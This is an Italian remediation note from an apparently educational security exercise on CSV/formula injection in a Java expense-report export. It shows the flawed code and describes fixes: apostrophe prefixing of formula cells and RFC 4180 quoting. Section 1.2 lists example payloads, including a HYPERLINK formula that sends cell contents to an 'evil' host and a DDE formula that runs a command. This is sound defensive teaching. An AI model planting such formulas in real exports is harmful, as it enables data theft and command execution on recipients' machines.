# FIX_NOTES - Modulo 10: CSV / Formula Injection

Documento tecnico sulla versione corretta (`remediation/`).

## 1. La debolezza

### 1.1 Campi scritti grezzi nel CSV

Nella versione originale [`ExpenseController.export`](../vulnerable/src/main/java/it/spesereport/expenses/web/ExpenseController.java)
descrizione e categoria vengono concatenate grezze nelle celle:

```java
csv.append(e.description()).append(",")
   .append(e.amount()).append(",")
   .append(e.category()).append("\n");
```

### 1.2 Da dato a formula

Un CSV e' solo testo, ma i fogli di calcolo (Excel, LibreOffice, Google Sheets) interpretano una cella
che **inizia** con `=`, `+`, `-`, `@` (o con tab/ritorno a capo) come **formula**. Esempi di payload:

- `=1+1` -> calcolo arbitrario;
- `=HYPERLINK("http://evil/?"&A1, "click")` -> esfiltrazione di celle via click;
- `=cmd|'/c calc'!A1` -> esecuzione di comandi via DDE (su configurazioni vulnerabili).

Chi apre il file esportato esegue la formula: e' un attacco verso il *destinatario* del CSV, non verso
il server. Senza quoting, inoltre, `,` `"` e i ritorni a capo nei campi possono **rompere la struttura**
del CSV (iniezione di colonne/righe).

### 1.3 Aggravante

I CSV di contabilita' sono aperti da terzi (amministrazione, revisori) spesso con macro abilitate: il
bersaglio e' esterno all'applicazione e difficile da controllare.

## 2. Contromisure implementate

| # | Contromisura | Dove |
|---|---|---|
| 1 | **Neutralizzazione del prefisso di formula**: se una cella inizia con `= + - @` (o tab/CR) viene anteposto un apostrofo `'`, cosi' il foglio di calcolo la tratta come testo. E' la difesa primaria. | [ExpenseController.java](src/main/java/it/spesereport/expenses/web/ExpenseController.java) (`csvCell`) |
| 2 | **Quoting RFC 4180**: ogni cella e' avvolta tra virgolette e le `"` interne sono raddoppiate, impedendo che `,` `"` o i ritorni a capo rompano la struttura del CSV. | [ExpenseController.java](src/main/java/it/spesereport/expenses/web/ExpenseController.java) (`csvCell`) |
| 3 | Limiti di lunghezza sui campi; gestione errori sicura con `errorId` e messaggio generico. | [ExpenseController.java](src/main/java/it/spesereport/expenses/web/ExpenseController.java), [ApiExceptionHandler.java](src/main/java/it/spesereport/expenses/web/ApiExceptionHandler.java) |

## 3. Perche' queste misure (e non altre)

- **Neutralizzare il prefisso e' la difesa specifica** per la formula injection: il problema non e'
  l'HTML o l'SQL, ma come un *foglio di calcolo* interpreta la prima cella. Anteporre `'` (o uno spazio)
  e' la raccomandazione OWASP e preserva il valore visibile.
- **Il quoting e' complementare**, non alternativo: risolve la rottura di struttura (CSV injection di
  colonne/righe), ma **non** basta da solo contro le formule, perche' `="=1+1"` resta una formula in
  molti strumenti. Servono entrambe.
- **Non ci si affida al solo `Content-Type`/download**: il file e' comunque aperto da terzi; la cella
  deve essere sicura di per se'.
- **Meglio non vietare i caratteri**: bloccare `=`/`+`/`-`/`@` romperebbe dati legittimi (numeri
  negativi, email). La neutralizzazione conserva il dato rendendolo inerte.

## 4. Verifica

Sulla versione corretta:

- una descrizione `=SUM(1+1)-...` viene esportata come cella neutralizzata (prefisso `'`) e quotata;
- lo stesso vale per la categoria e per qualunque campo testuale;
- i valori benigni (numeri, testo normale) restano leggibili e corretti.

La suite `tests/remediation` deve risultare interamente verde con server remediation su porta `8011`.

## 5. Raccomandazioni generali

- Neutralizzare il prefisso di formula in **tutte** le celle testuali degli export (CSV, TSV, XLSX).
- Applicare sempre il quoting RFC 4180 (o usare una libreria CSV che lo faccia) per evitare la rottura
  di struttura.
- Trattare i file esportati come contenuto potenzialmente aperto da terzi: la sicurezza va messa nel
  dato, non solo nel trasporto.
- Validare lunghezza/formato dei campi e non esporre dettagli di errore interni al client.
